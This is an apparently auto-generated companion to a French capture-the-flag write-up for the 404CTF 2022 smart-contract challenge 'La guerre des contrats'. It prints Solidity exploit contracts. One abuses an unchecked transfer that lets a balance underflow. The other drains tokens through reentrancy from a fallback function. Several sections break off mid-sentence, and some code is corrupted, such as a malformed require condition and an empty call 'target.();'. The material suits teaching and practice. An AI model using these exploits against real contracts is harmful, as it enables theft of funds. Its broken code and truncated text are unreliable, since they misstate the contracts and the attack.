# La guerre des contrats

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-06F58ED152DA539D`
> Repository: apoirrier/CTFs-writeups
> Original path: 404CTF2022/Web3/GuerreContrats.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/404CTF2022/Web3/GuerreContrats.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 404 CTF 2022
**Difficulty:** 

## Description

Le contrat simule une banque qui gère des comptes pour ses clients. On a accès à 3 fonctions intéressantes: getMoney: on entre un entier non signé plus petit que 10000, et ce montant est ajouté à notre compte. On ne peut appeler cette fonction qu'une fois par an (et par contrat). transfer: si l'appelant a un compte en banque dans le positif, il transfère numTokens à receiver. enterHallebarde: il faut avoir 100 ether (ou être le boss, mais cela a peu de chance d'arriver) pour devenir membre de Hallebarde. Une fois membre, on peut se connecter avec netcat à l'adresse donnée et avoir le flag.

## Concept

Reproduce the documented solution for La guerre des contrats and recover the flag.

## Objective

Reproduce the documented solution for La guerre des contrats and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed.

## Indicators

- Challenge 1/2
- Solution
- Challenge 2/2
- Attaque

## Tools

netcat

## Phases

### analysis: Challenge 1/2

Agent, nous avons découvert un smart contract de Hallebarde qui permet d'obtenir de l'argent gratuitement. Il sert également à s'authentifier en tant que nouveau membre de Hallebarde. Nous voulons que vous vous fassiez passer pour un de leurs membres. Nous avons récemment trouvé un endpoint qui semble leur servir de portail de connexion. Introduisez-vous dans leur système et récupérez toutes les informations sensibles que vous pourrez trouver. Contrat à l'adresse : 0xb8c77090221FDF55e68EA1CB5588

Documented artifact:
pragma solidity 0.7.6;

contract FreeMoney {

    mapping (address => uint256) balances;
    mapping(address => uint256) lastWithdrawTime;
    mapping(address => bool) isHallebardeMember;
    address private boss;

    constructor() public {
        boss = msg.sender;
    }

    function getMoney(uint256 numTokens) public {
        require(numTokens = lastWithdrawTime[msg.sender] + 365 days, "Vous devez attendre un an entre chaque demande d'argent.");
        balances[msg.sender] += numTokens;
        lastWithdrawTime[msg.sender] = block.timestamp;
    }

    function reset() public {
        balances[msg.sender] = 0;
        lastWithdrawTime[msg.sender] = 0;
    }

    function transfer(address receiver, uint256 numTokens) public returns (bool) {
        require(balances[msg.sender] > 0);
        balances[msg.sender] -= numTokens;
        balances[receiver] += numTokens;
        return true;
    }    

    function enterHallebarde() public {
        require(bala

### exploitation: Solution

On remarque que si transfer vérifie que notre compte a de l'argent, mais ne vérifie pas que l'argument numToken donné est bien inférieur à la somme sur le compte. Rien ne m'empêche donc de donner 100 ether à un autre compte. Ainsi, je crée deux contrats: Attack va s'inscrire à la banque, Attack2 également, puis va donner 100 ether à Attack. Enfin, Attack va pouvoir devenir membre de Hallebarde. A noter que le compte de Attack2 va être en négatif, mais comme le type est uint256, sa somme va en fa

Documented artifact:
contract Attack {
    FreeMoney public target;
    constructor(address _address) public {
        target = FreeMoney(_address);
        target.getMoney(5000);
    }

    function connect() public {
        target.enterHallebarde();
    }
}

contract Attack2 {
    FreeMoney public target;
    constructor(address _address, address _other) public {
        target = FreeMoney(_address);
        target.getMoney(5000);
        target.transfer(_other, 100 ether);
    }
}

### analysis: Challenge 2/2

Agent, maintenant que vous avez des compétences un peu plus approfondies en web3, nous aimerions faire appel à vos compétences dans une situation plus délicate. Nous avons décelé des traces d'activités suspectes à l'adresse 0xD5c0873f147cECF336fEEF1a28474716C745Df86. Hallebarde essaye apparemment de créer sa propre cryptomonnaie. De plus, il semble que les plus anciens membres de Hallebarde puissent récupérer une sorte de pass VIP. Utilisez ce pass pour obtenir des informations seulement connues

Documented artifact:
contract HallebardeToken is IERC20 {
    using SafeMath for uint256;

    string public constant name = "Hallebarde";
    string public constant symbol = "HLB";
    uint8 public constant decimals = 18;

    mapping(address => uint256) balances;
    mapping(address => mapping (address => uint256)) allowed;
    mapping(address => uint256) seniority;
    mapping(address => uint256) lastWithdrawTime;

    uint256 private vipPass;
    address private boss;
    uint256 totalSupply_;

    constructor(string memory _password) public {
        totalSupply_ = 1000000 ether;
        balances[msg.sender] = 1000 ether;
        balances[address(this)] = 999000 ether;
        seniority[msg.sender] = 10*365 days;
        boss = msg.sender;
        rand(_password);
    }

    function rand(string memory _password) public onlyOwner {
        vipPass = uint(keccak256(abi.encodePacked(
        msg.sender,
        block.timestamp,
        block.difficulty,
        vipPass,
        ba

### analysis: Attaque

Ainsi, si l'appelant a pour fallback une fonction qui rappelle sellHLB, le premier appel va être bloqué à l'étape 5, et donc l'étape 7 de mise à jour de la date de retrait n'est pas effectuée tout de suite. Le second appel va donc toujours vérifier l'étape 2, et va pouvoir effectuer à nouveau un retrait. Une fois la chaîne d'appels terminés, les étapes 6 et 7 vont toutes réussir, et donc on aura pu effectuer de nombreux retraits, ce qui aura augmenté notre séniorité. Le contrat suivant effectue

Documented artifact:
contract Attack {
    HallebardeToken public target;
    uint private fallback_called;

    constructor(address _address) public payable {
        address payable payableAddress = payable(_address);
        target = HallebardeToken(payableAddress);
        fallback_called = 0;
        target.();
    }

    function sell() public {
        target.sellHLB(1);
    }

    function senior() external view returns (uint256) {
        return target.senior();
    }

    function fc() external view returns (uint) {
        return fallback_called;
    }

    fallback () external payable {
        if(fallback_called <= 50) {
            fallback_called += 1;
            target.sellHLB(1);
        }
    }
}

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `404CTF2022/Web3/GuerreContrats.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/404CTF2022/Web3/GuerreContrats.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
